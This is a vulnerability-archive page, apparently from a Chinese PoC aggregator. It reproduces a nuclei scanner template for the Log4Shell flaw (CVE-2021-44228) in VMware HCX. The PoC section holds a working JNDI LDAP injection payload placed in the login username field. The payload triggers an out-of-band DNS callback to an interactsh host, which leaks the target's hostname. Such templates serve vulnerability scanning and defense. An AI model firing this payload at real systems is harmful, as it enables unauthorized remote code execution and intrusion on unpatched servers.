---
title: 'vmware-hcx-log4j-rce: VMware HCX - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: apache
product: VMware HCX
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-hcx-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/Scucqq8JlH_VxoMnCjfWYChUa2ge0syGqeTd1MxWZbl7U55VKUHMzI5d-CDc6ASI8gBOgi23Npkq2wZsal2H4VifRWrUmlxDm_AXyqvOB-2gbC37FLRpQpsK5Q
references:
- https://github.com/UberGuidoZ/VMware_Log4J
- https://support.broadcom.com/web/ecx/support-content-notification/-/external/content/SecurityAdvisories/0/23618
- https://www.vmware.com/security/advisories/VMSA-2021-0028.html
- https://blogs.vmware.com/security/2021/12/vmsa-2021-0028-log4j-what-you-need-to-know.html
- https://isc.sans.edu/diary/31762
- https://www.rapid7.com/blog/post/2021/12/10/widespread-exploitation-of-critical-remote-code-execution-in-apache-log4j/
- https://unit42.paloaltonetworks.com/apache-log4j-vulnerability-cve-2021-44228/
- https://cve.imfht.com/poc_detail/97644b5acae7ec74d6920060bb055eb426fa9d24
- https://community.broadcom.com/vmware-cloud-foundation/discussion/cve-2021-44228-apache-log4j-remote-code-execution-vulnerability
- https://docs.vmware.com/en/VMware-HCX/4.2.4/rn/VMware-HCX-424-Release-Notes.html
---

# vmware-hcx-log4j-rce: VMware HCX - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Scucqq8JlH_VxoMnCjfWYChUa2ge0syGqeTd1MxWZbl7U55VKUHMzI5d-CDc6ASI8gBOgi23Npkq2wZsal2H4VifRWrUmlxDm_AXyqvOB-2gbC37FLRpQpsK5Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：VMware HCX
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

VMware HCX is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.

## PoC

```yaml
id: vmware-hcx-log4j-rce

info:
  name: VMware HCX - Remote Code Execution (Apache Log4j)
  author: pussycat0x,DhiyaneshDK
  severity: critical
  description: VMware HCX is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.
  reference:
    - https://www.vmware.com/security/advisories/VMSA-2021-0028.html
    - https://logging.apache.org/log4j/2.x/security.html
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77,CWE-502
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"VMware HCX"
  tags: cve,cve2021,rce,jndi,log4j,vmware,kev,oast,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'

http:
  - raw:
      - |
        @timeout: 10s
        POST /hybridity/api/sessions HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json
        Content-Type: application/json
        Origin: {{BaseURL}}

        {
          "authType": "password",
          "username": "${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}}",
          "password": "admin"
        }

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 490a0046304402204b3aa645addfb74b83408148c5a3ce8fc03bac519bee4356c39e039088371c2b022018eabde1fefad9ecf52232a50352d260338ac6746c61562798209ff1f78b8cd9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vmware-hcx-log4j-rce-vmware-hcx-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_vmware-hcx-log4j-rce-vmware-hcx-remote-code-execution-apache-log4j.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-hcx-log4j-rce.yaml
- https://github.com/UberGuidoZ/VMware_Log4J
- https://support.broadcom.com/web/ecx/support-content-notification/-/external/content/SecurityAdvisories/0/23618
- https://www.vmware.com/security/advisories/VMSA-2021-0028.html
- https://blogs.vmware.com/security/2021/12/vmsa-2021-0028-log4j-what-you-need-to-know.html
- https://isc.sans.edu/diary/31762
- https://www.rapid7.com/blog/post/2021/12/10/widespread-exploitation-of-critical-remote-code-execution-in-apache-log4j/
- https://unit42.paloaltonetworks.com/apache-log4j-vulnerability-cve-2021-44228/
- https://cve.imfht.com/poc_detail/97644b5acae7ec74d6920060bb055eb426fa9d24
- https://community.broadcom.com/vmware-cloud-foundation/discussion/cve-2021-44228-apache-log4j-remote-code-execution-vulnerability
- https://docs.vmware.com/en/VMware-HCX/4.2.4/rn/VMware-HCX-424-Release-Notes.html
